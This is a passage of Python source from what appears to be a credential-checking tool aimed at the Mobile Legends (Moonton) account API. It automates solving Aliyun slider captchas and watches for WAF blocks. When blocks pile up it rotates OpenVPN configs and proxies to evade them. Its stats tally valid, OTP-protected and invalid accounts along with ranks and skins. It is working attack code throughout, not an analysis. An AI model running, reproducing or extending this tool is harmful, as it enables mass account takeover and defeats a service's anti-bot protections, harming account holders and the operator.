    const s = document.getElementById('aliyunCaptcha-sliding-slider')
           || document.querySelector('.btn_slide')
           || document.querySelector('[id*="sliding-slider"]')
           || document.querySelector('[class*="btn_slide"]');
    if (!v(s)) return null;
    try { s.scrollIntoView({ block: 'center', inline: 'center', behavior: 'instant' }); } catch(_) {}
    const r = s.getBoundingClientRect();
    if (r.width <= 0 || r.height <= 0) return null;
    const track = document.getElementById('aliyunCaptcha-sliding-body')
               || document.querySelector('.nc_scale')
               || document.querySelector('[id*="sliding-body"]')
               || s.closest('#WAF_NC_WRAPPER')
               || s.parentElement;
    const tr = track ? track.getBoundingClientRect() : r;
    const inner = (track && track.clientWidth) ? track.clientWidth : tr.width;
    const cLeft = (track && track.clientLeft) ? track.clientLeft : 0;
    const sw = s.offsetWidth || r.width;
    const rawMt = Math.max(Math.ceil(inner - sw), Math.ceil((tr.x + cLeft + inner) - (r.x + r.width)));
    return { x: r.x, y: r.y, w: r.width, h: r.height, mt: rawMt > 20 ? rawMt : 185, tx: tr.x };
}"""

_SLIDER_STATE_JS = """() => {
    const v = el => {
        if (!el) return false;
        const r = el.getBoundingClientRect();
        if (r.width <= 0 || r.height <= 0) return false;
        const cs = getComputedStyle(el);
        return cs.display !== 'none' && cs.visibility !== 'hidden' && parseFloat(cs.opacity || '1') > 0;
    };
    const b = document.getElementById('waf_nc_block') || document.getElementById('WAF_NC_WRAPPER');
    const s = document.getElementById('aliyunCaptcha-sliding-slider')
           || document.querySelector('.btn_slide')
           || document.querySelector('[id*="sliding-slider"]')
           || document.querySelector('[class*="btn_slide"]');
    const vis = v(b) || v(s) || v(document.querySelector('.nc_scale'));
    const txt = ((b || document.getElementById('aliyunCaptcha-sliding-body'))?.textContent || '');
    return { vis, failed: txt.includes('Verification failed') };
}"""

_DISMISS_NOTICE_JS = "() => { const m = document.querySelector('.notice-mask'); if (!m) return false; const b = m.querySelector('button'); if (b) b.click(); m.remove(); return true; }"

_REFRESH_SLIDER_SELECTORS = (
    '#aliyunCaptcha-sliding-refresh',
    '#aliyunCaptcha-sliding-fail-text',
    '#aliyunCaptcha-btn-refresh',
)

async def _try_refresh_slider(page, stuck_right: bool = False) -> dict | None:
    """Click Aliyun captcha refresh when failed/stuck and poll briefly for a fresh slider box."""
    clicked_trusted = False
    if hasattr(page, 'locator'):
        for sel in _REFRESH_SLIDER_SELECTORS:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0:
                    await loc.click(timeout=1200)
                    clicked_trusted = True
                    break
            except Exception:
                pass
    if not clicked_trusted:
        await page.evaluate("""(stuckRight) => {
            const rf = document.querySelector('#aliyunCaptcha-sliding-refresh, #aliyunCaptcha-btn-refresh, #aliyunCaptcha-sliding-fail-text, [id*="refresh"], [class*="refresh"], .aliyunCaptcha-refresh, .nc_iconfont, #aliyunCaptcha-sliding-body');
            if (rf && (stuckRight || (document.body.innerText || '').includes('Verification failed'))) rf.click();
        }""", bool(stuck_right))
    refreshed_box = None
    for _ in range(35):
        await asyncio.sleep(0.10)
        refreshed_box = await page.evaluate(_SLIDER_BOX_JS)
        if refreshed_box and (refreshed_box.get('tx') is None or abs(refreshed_box['x'] - refreshed_box['tx']) <= 3):
            break
    if refreshed_box and _USING_PATCHRIGHT:
        await asyncio.sleep(0.05)
    return refreshed_box

async def _solve_waf_impl(page, ctx, drag_lock: asyncio.Lock | None = None, bring_front: bool = False) -> bool:
    with contextlib.suppress(Exception):
        page._waf_f011 = False
        page._waf_f001 = False
        page._waf_f010 = False
    if _USING_PATCHRIGHT:
        with contextlib.suppress(Exception):
            await page.evaluate(_DISMISS_NOTICE_JS)
    try:
        st0 = await page.evaluate(_SLIDER_STATE_JS)
        has = bool(st0 and st0.get('vis'))
    except Exception:
        return False
    if not has:
        return True

    box = None
    if st0.get('failed'):
        try:
            box = await _try_refresh_slider(page, stuck_right=True)
        except Exception:
            box = None
    if not box:
        _mount_waits = (0.05, 0.05, 0.07, 0.09, 0.12, 0.15)
        _mount_cap = 35 if _USING_PATCHRIGHT else 28
        for _mi in range(_mount_cap):  # wait for cold Aliyun slider to mount
            try:
                box = await page.evaluate(_SLIDER_BOX_JS)
            except Exception:
                box = None
            if box:
                break
            if _mi == 2 and hasattr(page, 'locator'):
                # If a failed/refresh prompt is already rendered without a slider knob, refresh immediately.
                try:
                    _has_rf = False
                    for _rsel0 in _REFRESH_SLIDER_SELECTORS:
                        if await page.locator(_rsel0).first.count() > 0:
                            _has_rf = True
                            break
                    if _has_rf:
                        box = await _try_refresh_slider(page, stuck_right=True)
                        if box:
                            break
                except Exception:
                    pass
            await asyncio.sleep(_mount_waits[_mi] if _mi < len(_mount_waits) else 0.18)
    if not box:
        return False

    verdict_q: list[str] = []
    verdict_evt = asyncio.Event()
    ver_req_evt = asyncio.Event()
    attempt_gen = [-1]

    def _on_waf_req(req):
        try:
            u_low = (getattr(req, 'url', '') or '').lower()
            if attempt_gen[0] >= 0 and ('verify' in u_low or 'nocaptcha' in u_low or 'analyze' in u_low):
                ver_req_evt.set()
        except Exception:
            pass

    async def _on_waf_resp(resp):
        try:
            u_low = (resp.url or '').lower()
            if 'verify' not in u_low and 'nocaptcha' not in u_low and 'analyze' not in u_low:
                return
            ct = (resp.headers.get('content-type') or '').lower()
            if 'json' not in ct and 'javascript' not in ct and 'text' not in ct:
                return
            req_gen = attempt_gen[0]
            if req_gen < 0:
                return
            txt = await resp.text()
            if attempt_gen[0] != req_gen:
                return
            if 'VerifyCode' not in txt and 'VerifyResult' not in txt:
                return
            m_vc = re.search(r'"VerifyCode"\s*:\s*"([A-Za-z0-9]+)"', txt)
            if m_vc:
                verdict_q.append(m_vc.group(1).upper())
                verdict_evt.set()
            elif re.search(r'"VerifyResult"\s*:\s*false\b', txt, re.I):
                verdict_q.append('FAIL')
                verdict_evt.set()
            elif re.search(r'"VerifyResult"\s*:\s*true\b', txt, re.I):
                verdict_q.append('T001')
                verdict_evt.set()
        except Exception:
            pass

    has_req_ev = hasattr(page, 'on')
    if has_req_ev:
        page.on("request", _on_waf_req)
        page.on("response", _on_waf_resp)
    try:
        def _next_mult(cur_m: float, vc: str = '') -> float:
            if _USING_PATCHRIGHT:
                return 1.0 if (vc in ('F001', 'F010') or cur_m > 1.0) else 1.04
            if vc == 'F015':
                return 1.04
            return 1.04 if cur_m < 1.0 else 0.96

        if _USING_PATCHRIGHT and not getattr(page, '_obv_warmed', False):
            # Aliyun Captcha needs a brief beat after DOM mount for pointer/sensor init before mousedown.
            await asyncio.sleep(0.18 if _PLAT['is_win'] else 0.28)
        mult = 1.0
        last_fail_why = ''
        for _try_idx in range(3):
            if _try_idx > 0:
                try:
                    await asyncio.sleep(0.20)
                    cur_box = await page.evaluate(_SLIDER_BOX_JS)
                    stuck_right = bool(cur_box and cur_box.get('tx') is not None and (cur_box['x'] - cur_box['tx']) > 25)
                    if cur_box is None or stuck_right or _USING_PATCHRIGHT:
                        refreshed_box = await _try_refresh_slider(page, stuck_right=bool(cur_box is None or stuck_right))
                        if refreshed_box:
                            box = refreshed_box
                        elif cur_box:
                            box = cur_box
                    elif cur_box:
                        box = cur_box
                except Exception:
                    pass
            attempt_gen[0] = _try_idx
            prev_fail_why = last_fail_why
            last_fail_why = ''
            verdict_q.clear()
            verdict_evt.clear()
            ver_req_evt.clear()
            async def _do_drag():
                nonlocal box
                if bring_front:
                    try:
                        await page.bring_to_front()
                    except Exception:
                        pass
                try:
                    box = await page.evaluate(_SLIDER_BOX_JS) or box
                except Exception:
                    pass
                sx = box["x"] + box["w"] / 2
                sy = box["y"] + box["h"] / 2
                variant_dist = int(box.get("mt", 185) * mult)
                if _try_idx == 0:
                    return await _human_drag(page, ctx, sx, sy, variant_dist)
                use_slow_retry = bool(_try_idx >= 2 and prev_fail_why in ('F001', 'F010', 'short_x', 'dom_failed'))
                try:
                    return await _human_drag(page, ctx, sx, sy, variant_dist, fast=False, retry_slow=use_slow_retry)
                except TypeError:
                    try:
                        return await _human_drag(page, ctx, sx, sy, variant_dist, fast=False)
                    except TypeError:
                        return await _human_drag(page, ctx, sx, sy, variant_dist)

            if drag_lock is not None:
                async with drag_lock:
                    try:
                        drag_ok = await asyncio.wait_for(_do_drag(), timeout=15.0)
                    except asyncio.TimeoutError:
                        drag_ok = False
            else:
                try:
                    drag_ok = await asyncio.wait_for(_do_drag(), timeout=15.0)
                except asyncio.TimeoutError:
                    drag_ok = False
            if not drag_ok:
                last_fail_why = 'drag_timeout'
                mult = _next_mult(mult)
                continue
            _drag_done_t = time.monotonic()
            still = True
            t001_seen = False
            if _USING_PATCHRIGHT and not verdict_q and not ver_req_evt.is_set():
                # Only skip wait if verify.captcha never fired and knob snapped back left or stopped >12px short of target.
                await asyncio.sleep(0.25 if _PLAT['is_win'] else 0.45)
                if not verdict_q and not ver_req_evt.is_set():
                    try:
                        _b_post = await page.evaluate(_SLIDER_BOX_JS)
                        _st_post = await page.evaluate(_SLIDER_STATE_JS)
                        _short_x = _b_post and _st_post and _st_post.get('vis') and not _st_post.get('failed') and (
                            (_b_post['x'] - _b_post['tx']) < 15
                            or (_b_post.get('mt') and (_b_post['tx'] + _b_post['mt'] - _b_post['x']) > 12)
                        )
                        if _short_x:
                            await asyncio.sleep(0.15 if _PLAT['is_win'] else 0.25)
                            if not verdict_q and not ver_req_evt.is_set():
                                last_fail_why = 'short_x'
                                mult = _next_mult(mult)
                                continue
                    except Exception:
                        pass
            _poll_end = time.monotonic() + (13.0 if _USING_PATCHRIGHT else 5.0)
            while time.monotonic() < _poll_end:
                try:
                    await asyncio.wait_for(verdict_evt.wait(), timeout=(0.04 if t001_seen else 0.20))
                except asyncio.TimeoutError:
                    pass
                vcode = verdict_q[-1] if verdict_q else ''
                if verdict_evt.is_set():
                    verdict_evt.clear()
                if vcode and (vcode.startswith('F') or vcode == 'FAIL'):
                    still = True
                    last_fail_why = vcode
                    mult = _next_mult(mult, vcode)
                    if vcode == 'F011':
                        with contextlib.suppress(Exception):
                            page._waf_f011 = True
                    break
                if vcode == 'T001' and not t001_seen:
                    t001_seen = True
                    _poll_end = min(_poll_end, time.monotonic() + 0.06)
                try:
                    st_now = await page.evaluate(_SLIDER_STATE_JS)
                    still = bool(st_now and st_now.get('vis'))
                    if not still:
                        break
                    if st_now and st_now.get('failed'):
                        t001_seen = False
                        still = True
                        last_fail_why = last_fail_why or 'dom_failed'
                        mult = _next_mult(mult)
                        break
                except Exception as ex:
                    if 'execution context was destroyed' in str(ex).lower():
                        await asyncio.sleep(0.25)
                        if not t001_seen and verdict_q and verdict_q[-1] == 'T001':
                            t001_seen = True
                        try:
                            st_now = await page.evaluate(_SLIDER_STATE_JS)
                            still = bool(st_now and st_now.get('vis'))
                            if not still:
                                break
                        except Exception:
                            pass
                        if t001_seen:
                            still = False
                            break
                    still = True
                    last_fail_why = 'eval_err'
                    break
                _ver_req_grace = 4.0 if PROXY_ENABLED else 2.2
                if _USING_PATCHRIGHT and not ver_req_evt.is_set() and not verdict_q and not t001_seen and (time.monotonic() - _drag_done_t) >= _ver_req_grace:
                    still = True
                    last_fail_why = 'no_verify_req'
                    mult = _next_mult(mult)
                    break
            if (not still) or t001_seen:
                stats['waf_solved'] += 1
                if not _TUI_ACTIVE:
                    clear_line()
                    p_out(f"  {c(GREEN)}→ slider solved ✓{W}")
                print_progress()
                return True
            if getattr(page, '_waf_f011', False):
                break
            if not verdict_q:
                if not last_fail_why:
                    last_fail_why = 'poll_timeout' if ver_req_evt.is_set() else 'still_visible'
                mult = _next_mult(mult)
    finally:
        for _ev_w, _fn_w in (("request", _on_waf_req), ("response", _on_waf_resp)):
            try:
                page.remove_listener(_ev_w, _fn_w)
            except Exception:
                pass

    if last_fail_why in ('F001', 'F010', 'short_x') and not getattr(page, '_waf_f011', False):
        with contextlib.suppress(Exception):
            page._waf_f001 = True
            page._waf_f010 = (last_fail_why == 'F010')
    if not _TUI_ACTIVE:
        clear_line()
        p_out(f"  {c(GOLD)}→ slider failed ({last_fail_why or 'still visible'}){W}")
    print_progress()
    return False

async def fetch_public_ip(timeout_s: float = 3.0) -> str:
    """Fetch public exit IP via active VPN (pure stdlib IPv4/IPv6 validation)."""
    import ipaddress
    endpoints = (
        'https://api.ipify.org',
        'https://ifconfig.me/ip',
        'https://1.1.1.1/cdn-cgi/trace',
    )
    loop = asyncio.get_running_loop()
    def _probe() -> str:
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        for url in endpoints:
            try:
                req = urllib.request.Request(url, headers={'User-Agent': 'curl/8.0'})
                with opener.open(req, timeout=timeout_s) as r:
                    txt = r.read(512).decode('utf-8', errors='ignore').strip()
                if 'ip=' in txt:
                    for ln in txt.splitlines():
                        if ln.startswith('ip='):
                            txt = ln[3:].strip()
                            break
                txt = txt.splitlines()[0].strip() if txt else ''
                ipaddress.ip_address(txt)
                return txt
            except Exception:
                continue
        return 'unknown'
    try:
        return await asyncio.wait_for(loop.run_in_executor(None, _probe), timeout=timeout_s * 3.0 + 2.0)
    except Exception:
        return 'unknown'

def _find_warp_cli() -> str | None:
    cands = [
        shutil.which('warp-cli') or '',
        r'C:\Program Files\Cloudflare\Cloudflare WARP\warp-cli.exe',
    ]
    for p in cands:
        if p and os.path.isfile(p):
            return p
    return None

def _find_openvpn_bin() -> str | None:
    cands = [
        shutil.which('openvpn') or '',
        r'C:\Program Files\OpenVPN\bin\openvpn.exe',
        r'C:\Program Files (x86)\OpenVPN\bin\openvpn.exe',
        '/usr/sbin/openvpn',
        '/usr/bin/openvpn',
        '/data/data/com.termux/files/usr/bin/openvpn',
    ]
    for p in cands:
        if p and os.path.isfile(p):
            return p
    return None

async def _probe_direct_moonton_ms(timeout_s: float = 6.0) -> tuple[bool, str, int]:
    """Test internet connectivity + Moonton API latency through the active network/VPN interface."""
    if PROXY_ENABLED:
        return False, "Refused direct probe in proxy mode", 99999
    loop = asyncio.get_running_loop()
    def _do():
        t0 = time.perf_counter()
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        req = urllib.request.Request(
            'https://accountmtapi.mobilelegends.com/',
            method='HEAD',
            headers={'User-Agent': 'Mozilla/5.0'},
        )
        try:
            with opener.open(req, timeout=timeout_s) as resp:
                code = resp.status if hasattr(resp, 'status') else 200
        except urllib.error.HTTPError as he:
            code = he.code
            try:
                he.close()
            except Exception:
                pass
        return code, int((time.perf_counter() - t0) * 1000)
    try:
        code, ms = await asyncio.wait_for(loop.run_in_executor(None, _do), timeout=timeout_s + 1.5)
        if code == 405:
            return False, f"HTTP 405 WAF Block ({ms}ms)", ms
        if code in (400, 402, 403, 407, 429) or code >= 500:
            return False, f"HTTP {code} Error", ms
        if ms > MAX_PROXY_PING_MS:
            return False, f"Slow {ms}ms > {MAX_PROXY_PING_MS}ms", ms
        return True, f"OK ({ms}ms)", ms
    except asyncio.TimeoutError:
        return False, "Timeout (no internet / blocked)", 99999
    except Exception as e:
        return False, str(e)[:48] or "Connection failed", 99999

def _resolve_host_ipv4(host: str) -> str:
    """Resolve Induk hostname/URL to IPv4 for non-tunnel bypass routing."""
    raw = (host or '').strip()
    if not raw:
        return ''
    if '://' in raw:
        raw = urllib.parse.urlparse(raw).hostname or ''
    elif ':' in raw and raw.count(':') == 1:
        raw = raw.split(':', 1)[0]
    raw = raw.strip('[] ')
    if not raw:
        return ''
    try:
        import socket
        return socket.gethostbyname(raw)
    except Exception:
        return ''


def _build_induk_bypass_route_cmd(induk_ip: str, dev: str, gw: str = '') -> list[str]:
    if gw:
        return ['route', 'replace', f'{induk_ip}/32', 'via', gw, 'dev', dev]
    return ['route', 'replace', f'{induk_ip}/32', 'dev', dev]


def _build_status_snapshot(
    stats_dict: dict,
    perf,
    vpn_coord=None,
    top_hits=None,
    live_logs=None,
    last_heal: dict | None = None,
    live_pool=None,
    vpnpool_cfg=None,
    meter_proxy=None,
) -> dict:
    is_drop, tag, desc, pct, cur_r, peak_r = perf.evaluate()
    ck = int(stats_dict.get('checked') or 0)
    tot = int(stats_dict.get('total') or 0)
    elapsed = max(time.time() - float(stats_dict.get('start') or time.time()), 0.1) if stats_dict.get('start') else 0.0
    rate = (ck / elapsed) if (elapsed > 0 and ck > 0) else float(cur_r or 0.0)
    eta_s = int((tot - ck) / rate) if (rate > 0 and tot > ck) else 0
    vpc = vpnpool_cfg if vpnpool_cfg is not None else _VPNPOOL_CFG
    is_gw = bool(vpc.get('api_url') and vpc.get('api_lease_id'))
    prov_name = ''
    if vpn_coord and vpn_coord.cur_ovpn_cfg:
        prov_fn = getattr(vpn_coord, 'ovpn_provider_of', None)
        prov_name = prov_fn(vpn_coord.cur_ovpn_cfg) if callable(prov_fn) else os.path.basename(os.path.dirname(vpn_coord.cur_ovpn_cfg))
    rot_set = vpc.get('rotating') or set()
    dead_set = vpc.get('dead_proxies') or set()
    if is_gw:
        if live_pool:
            usable_cnt = sum(
                1 for p_item in live_pool
                if p_item.get('server', '') not in rot_set
                and (p_item.get('server', ''), p_item.get('username') or '') not in rot_set
                and p_item.get('server', '') not in dead_set
                and (p_item.get('server', ''), p_item.get('username') or '') not in dead_set
            )
            # Only mark ROTATING when zero usable proxies remain (workers stalled);
            # background slot rotation with >=1 healthy proxy stays RUNNING.
            is_rot = usable_cnt == 0
        else:
            is_rot = False
    else:
        is_rot = bool(vpn_coord.rotating) if vpn_coord else False
    vpn_info = {
        'mode': 'ufasproxy' if is_gw else ('ovpn' if (vpn_coord and vpn_coord.ovpn_files) else 'direct'),
        'proxy_live': usable_cnt if is_gw else 0,
        'ovpn': os.path.basename(vpn_coord.cur_ovpn_cfg) if (vpn_coord and vpn_coord.cur_ovpn_cfg) else '',
        'provider': prov_name,
        'exit_ip': vpn_coord.current_ip if vpn_coord else '',
        'rotating': is_rot,
        'rotations': int(vpn_coord.rotations) if vpn_coord else 0,
        'consec_waf_rate': int(vpn_coord.consec_waf_rate) if vpn_coord else 0,
        'waf_threshold': int(vpn_coord.waf_threshold) if vpn_coord else 0,
        'ovpn_total': len(vpn_coord.ovpn_files) if vpn_coord else 0,
        'ovpn_penalized': len(vpn_coord.ovpn_penalties) if vpn_coord else 0,
        'ovpn_cooldown_count': sum(
            1 for k, t in (vpn_coord.ovpn_cooldown_until.items() if vpn_coord else ())
            if k.endswith('.ovpn') and t > time.monotonic()
        ),
        'node_score': round(float(vpn_coord.node_score(vpn_coord.cur_ovpn_cfg)), 3) if (vpn_coord and vpn_coord.cur_ovpn_cfg and hasattr(vpn_coord, 'node_score')) else 0.0,
    }
    exit_reason = str(stats_dict.get('exit_reason') or vpc.get('exit_reason') or '')
    mp_snap = meter_proxy if meter_proxy is not None else globals().get('_METER_PROXY')
    meter_hosts = mp_snap.top_hosts(15) if (mp_snap is not None and hasattr(mp_snap, 'top_hosts')) else []
    return {
        'ts': time.time(),
        'exit_reason': exit_reason,
        'stats': {
            'status': str(stats_dict.get('status') or 'RUNNING'),
            'exit_reason': exit_reason,
            'checked': ck,
            'total': tot,
            'valid': int(stats_dict.get('valid') or 0),
            'otp': int(stats_dict.get('otp') or 0),
            'invalid': int(stats_dict.get('invalid') or 0),
            'error': int(stats_dict.get('error') or 0),
            'waf': int(stats_dict.get('waf') or 0),
            'waf_solved': int(stats_dict.get('waf_solved') or 0),
            'waf_blocked': int(stats_dict.get('waf_blocked') or 0),
            'elapsed_sec': round(max(0.0, time.monotonic() - float(stats_dict.get('start') or time.monotonic())), 1) if stats_dict.get('start') else 0.0,
            'rate_per_sec': round(rate, 2),
            'cpm': int(round(rate * 60)),
            'eta_sec': eta_s,
            'workers_live': int(stats_dict.get('workers') or 0),
            'workers_total': int(stats_dict.get('workers_total') or 0),
            'bytes_used': int(stats_dict.get('bytes_used') or 0),
            'bytes_tx': int(stats_dict.get('bytes_tx') or 0),
            'bytes_rx': int(stats_dict.get('bytes_rx') or 0),
            'proxy_mode': str(stats_dict.get('proxy_mode') or 'vpn'),
            'lookup_pending': int(stats_dict.get('lookup_pending') or 0),
            'rank_mythic': int(stats_dict.get('rank_mythic') or 0),
            'rank_legend': int(stats_dict.get('rank_legend') or 0),
            'rank_epic': int(stats_dict.get('rank_epic') or 0),
            'rank_other': int(stats_dict.get('rank_other') or 0),
            'peak_skins': int(stats_dict.get('peak_skins') or 0),
            'peak_lvl': int(stats_dict.get('peak_lvl') or 0),
        },
        'smart': {
            'health': 'DROP' if is_drop else 'HEALTHY',
            'is_drop': bool(is_drop),
            'cause_tag': tag,
            'cause_desc': desc,
            'cause_pct': int(pct),
            'cur_rate': round(float(cur_r), 2),
            'peak_rate': round(float(peak_r), 2),
            'session_peak': round(float(perf.session_peak), 2),
            'target_workers': int(getattr(perf, 'target_workers', 0)),
            'min_workers': int(getattr(perf, 'min_workers', 1)),
            'max_workers': int(getattr(perf, 'max_workers', 0)),
            'live_workers': int(perf.live_workers()) if hasattr(perf, 'live_workers') else int(stats_dict.get('workers') or 0),
            'smart_note': str(getattr(perf, 'smart_note', '')),
            'stalls': {k: round(float(v), 2) for k, v in perf.totals.items()},
            'last_heal': dict(last_heal) if last_heal else None,
        },
        'vpn': vpn_info,
        'meter_hosts': meter_hosts,
        'top_hits': [_clean_tui(x) for x in list(top_hits or [])[:10]],
        'log_tail': [_clean_tui(x) for x in list(live_logs or [])[-50:]],
    }


def _write_json_atomic(path: str, data: dict):
    if not path:
        return
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)
    tmp = f"{path}.tmp.{os.getpid()}"
    try:
        with open(tmp, 'w', encoding='utf-8') as f:
            json.dump(data, f, ensure_ascii=False)
        for attempt in range(4):
            try:
                os.replace(tmp, path)
                return
            except PermissionError:
                if os.name != 'nt' or attempt == 3:
                    raise
                time.sleep(0.025)
    except Exception:
        with contextlib.suppress(OSError):
            if os.path.exists(tmp):
                os.unlink(tmp)
        raise


class VpnCoordinator:
    """Coordinate shared exit-IP VPN across workers (cooldown / --vpn-cmd / --vpn-wait / --vpn-ovpn-dir)."""
    def __init__(self, vpn_cmd: str = '', vpn_wait: bool = False, waf_threshold: int = 5,
                 waf_cooldown: float = 25.0, rotate_every: int = 0, ip_check: bool = True,
                 current_ip: str = 'unknown', ovpn_dir: str = '', ovpn_auth: str = '',
                 induk_host: str = ''):
        self.vpn_cmd = (vpn_cmd or '').strip()
        self.vpn_wait = bool(vpn_wait)
        self.waf_threshold = max(1, int(waf_threshold))
        self.waf_cooldown = max(3.0, float(waf_cooldown))
        self.rotate_every = max(0, int(rotate_every))
        self.ip_check = bool(ip_check)
        self.current_ip = current_ip or 'unknown'
        self.host_real_ip = 'unknown'
        self.ovpn_dir = (ovpn_dir or '').strip()
        self.ovpn_auth = (ovpn_auth or '').strip()
        self.induk_host = (induk_host or '').strip()
        self._non_tun_dev_gw = None
        self.ovpn_bin = None
        self.ovpn_files: list[str] = []
        self.ovpn_auth_map: dict[str, str] = {}
        self.ovpn_idx = 0
        self.cur_ovpn_cfg = ''
        self.ovpn_penalties: dict[str, int] = {}
        self.ovpn_cooldown_until: dict[str, float] = {}
        self.node_scores: dict[str, dict] = {}
        self._ovpn_proc = None
        self._ovpn_mgmt_port = 0
        self.ovpn_disable_dco = False
        self.ovpn_ignore_dns_block = False
        self.ovpn_started = False
        self.ovpn_failed = False
        self._linux_ssh_preserved = False
        if self.ovpn_dir:
            d_abs = os.path.abspath(self.ovpn_dir)
            if not os.path.isdir(d_abs) and not os.path.isabs(self.ovpn_dir):
                cand_base = os.path.join(BASE, self.ovpn_dir)
                if os.path.isdir(cand_base):
                    d_abs = os.path.abspath(cand_base)
            if not os.path.isdir(d_abs):
                raise RuntimeError(f".ovpn folder not found: {d_abs}")
            self.ovpn_dir = d_abs

            def _scan_dir_auth(folder_p: str) -> str:
                for cand in ('auth.txt', '.auth', 'pass.txt', 'credentials.txt'):
                    cp = os.path.join(folder_p, cand)
                    if os.path.isfile(cp):
                        return cp
                for fn in sorted(os.listdir(folder_p)):
                    if fn.lower().endswith('.auth') and os.path.isfile(os.path.join(folder_p, fn)):
                        return os.path.join(folder_p, fn)
                return ''

            top_ovpns = sorted(
                os.path.join(d_abs, f) for f in os.listdir(d_abs)
                if f.lower().endswith('.ovpn') and os.path.isfile(os.path.join(d_abs, f))
            )
            groups: list[list[str]] = []
            if top_ovpns:
                groups.append(top_ovpns)
            for sub in sorted(os.listdir(d_abs)):
                sub_p = os.path.join(d_abs, sub)
                if not os.path.isdir(sub_p):
                    continue
                sub_ovpns = sorted(
                    os.path.join(sub_p, f) for f in os.listdir(sub_p)
                    if f.lower().endswith('.ovpn') and os.path.isfile(os.path.join(sub_p, f))
                )
                if sub_ovpns:
                    sub_auth = _scan_dir_auth(sub_p)
                    for ovp in sub_ovpns:
                        self.ovpn_auth_map[ovp] = sub_auth
                    groups.append(sub_ovpns)
            from itertools import zip_longest
            for row in zip_longest(*groups):
                for item in row:
                    if item:
                        self.ovpn_files.append(item)
            if not self.ovpn_files:
                raise RuntimeError(f"No *.ovpn files found in folder: {d_abs}")
            self.ovpn_bin = _find_openvpn_bin()
            if not self.ovpn_bin:
                raise RuntimeError("openvpn binary not found. Please install OpenVPN first.")
            if not self.ovpn_auth:
                self.ovpn_auth = _scan_dir_auth(d_abs)
            elif not os.path.isfile(self.ovpn_auth):
                raise RuntimeError(f"OpenVPN auth file not found: {self.ovpn_auth}")
            if top_ovpns and self.ovpn_auth:
                for ovp in top_ovpns:
                    self.ovpn_auth_map[ovp] = self.ovpn_auth
        self.consec_waf_rate = 0
        self._recent_outcomes: deque[bool] = deque(maxlen=18)
        self.epoch = 0
        self.last_rotate_checked = 0
        self.rotations = 0
        self.rotating = False
        self.lock = asyncio.Lock()
        self.gate = asyncio.Event()
        self.gate.set()
        if self.ovpn_dir:
            self.node_scores = self._load_node_scores()

    @staticmethod
    def _parse_linux_default_route(route_out: str) -> tuple[str, str]:
        """Extract non-tunnel Linux default route (dev, gw) for anti-SSH-disconnect policy routing."""
        for ln in (route_out or '').splitlines():
            parts = ln.split()
            if not parts or parts[0] != 'default':
                continue
            dev = parts[parts.index('dev') + 1] if 'dev' in parts and parts.index('dev') + 1 < len(parts) else ''
            gw = parts[parts.index('via') + 1] if 'via' in parts and parts.index('via') + 1 < len(parts) else ''
            if dev and not dev.startswith(('tun', 'tap')):
                return dev, gw
        return '', ''

    async def _preserve_linux_vps_routes(self):
        """Install policy routing (table 100) so SSH/incoming traffic to the VPS real IP stays alive when OpenVPN updates the default route."""
        if os.name == 'nt' or not sys.platform.startswith('linux') or _PLAT['is_android']:
            return
        if hasattr(os, 'geteuid') and os.geteuid() != 0:
            return
        ip_bin = shutil.which('ip') or ('/sbin/ip' if os.path.isfile('/sbin/ip') else '/usr/sbin/ip')
        if not ip_bin or not os.path.isfile(ip_bin):
            return

        async def _run_ip(*args: str) -> tuple[int, str]:
            proc = await asyncio.create_subprocess_exec(
                ip_bin, *args,
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            out_b, _ = await asyncio.wait_for(proc.communicate(), timeout=4.0)
            return proc.returncode, (out_b or b'').decode('utf-8', errors='ignore')
        # Disable host IPv6 while Linux OpenVPN is active so dual-stack VPSes cannot leak IPv6 over eth0.
        for _v6p in ('/proc/sys/net/ipv6/conf/all/disable_ipv6', '/proc/sys/net/ipv6/conf/default/disable_ipv6'):
            if os.path.isfile(_v6p):
                with contextlib.suppress(OSError):
                    with open(_v6p, 'w') as _f6:
                        _f6.write('1\n')

        if self._linux_ssh_preserved:
            cached = self._non_tun_dev_gw
            if self.induk_host and cached:
                induk_ip = _resolve_host_ipv4(self.induk_host)
                if induk_ip:
                    try:
                        await _run_ip(*_build_induk_bypass_route_cmd(induk_ip, cached[0], cached[1]))
                    except Exception:
                        pass
            return
        self._linux_ssh_preserved = True

        try:
            rc, rt_out = await _run_ip('-4', 'route', 'show', 'default')
            if rc != 0:
                return
            dev, gw = self._parse_linux_default_route(rt_out)
            if not dev:
                return
            self._non_tun_dev_gw = (dev, gw)
            rc_a, addr_out = await _run_ip('-4', '-o', 'addr', 'show', 'dev', dev, 'scope', 'global')
            if rc_a != 0:
                return
            ips = []
            for ln in addr_out.splitlines():
                m = re.search(r'\binet\s+(\d+\.\d+\.\d+\.\d+)/', ln)
                if m and m.group(1) not in ips:
                    ips.append(m.group(1))
            if not ips:
                return
            await _run_ip('route', 'flush', 'table', '100')
            _, link_out = await _run_ip('-4', 'route', 'show', 'dev', dev, 'scope', 'link')
            for ln in link_out.splitlines():
                net_dst = ln.split()[0] if ln.split() else ''
                if net_dst and net_dst != 'default':
                    await _run_ip('route', 'replace', net_dst, 'dev', dev, 'scope', 'link', 'table', '100')
            if gw:
                await _run_ip('route', 'replace', 'default', 'via', gw, 'dev', dev, 'onlink', 'table', '100')
            else:
                await _run_ip('route', 'replace', 'default', 'dev', dev, 'table', '100')
            for iface in ('all', dev):
                rp = f"/proc/sys/net/ipv4/conf/{iface.replace('.', '/')}/rp_filter"
                if os.path.isfile(rp):
                    try:
                        with open(rp, 'w') as f:
                            f.write('2\n')
                    except Exception:
                        pass
            for ip_addr in ips:
                await _run_ip('rule', 'del', 'from', f'{ip_addr}/32', 'table', '100')
                rc_r, _ = await _run_ip('rule', 'add', 'from', f'{ip_addr}/32', 'table', '100', 'priority', '100')
                if rc_r == 0:
                    p_out(f"{c(GRAY)}[*] VPS/SSH policy route active: {ip_addr} -> {dev} (table 100) ✓{W}")
            if self.induk_host:
                induk_ip = _resolve_host_ipv4(self.induk_host)
                if induk_ip:
                    await _run_ip(*_build_induk_bypass_route_cmd(induk_ip, dev, gw))
                    p_out(f"{c(GRAY)}[*] Induk bypass route active: {induk_ip}/32 -> {dev} ✓{W}")
        except Exception as exc:
            dbg(f"preserve_linux_vps_routes note: {exc}")

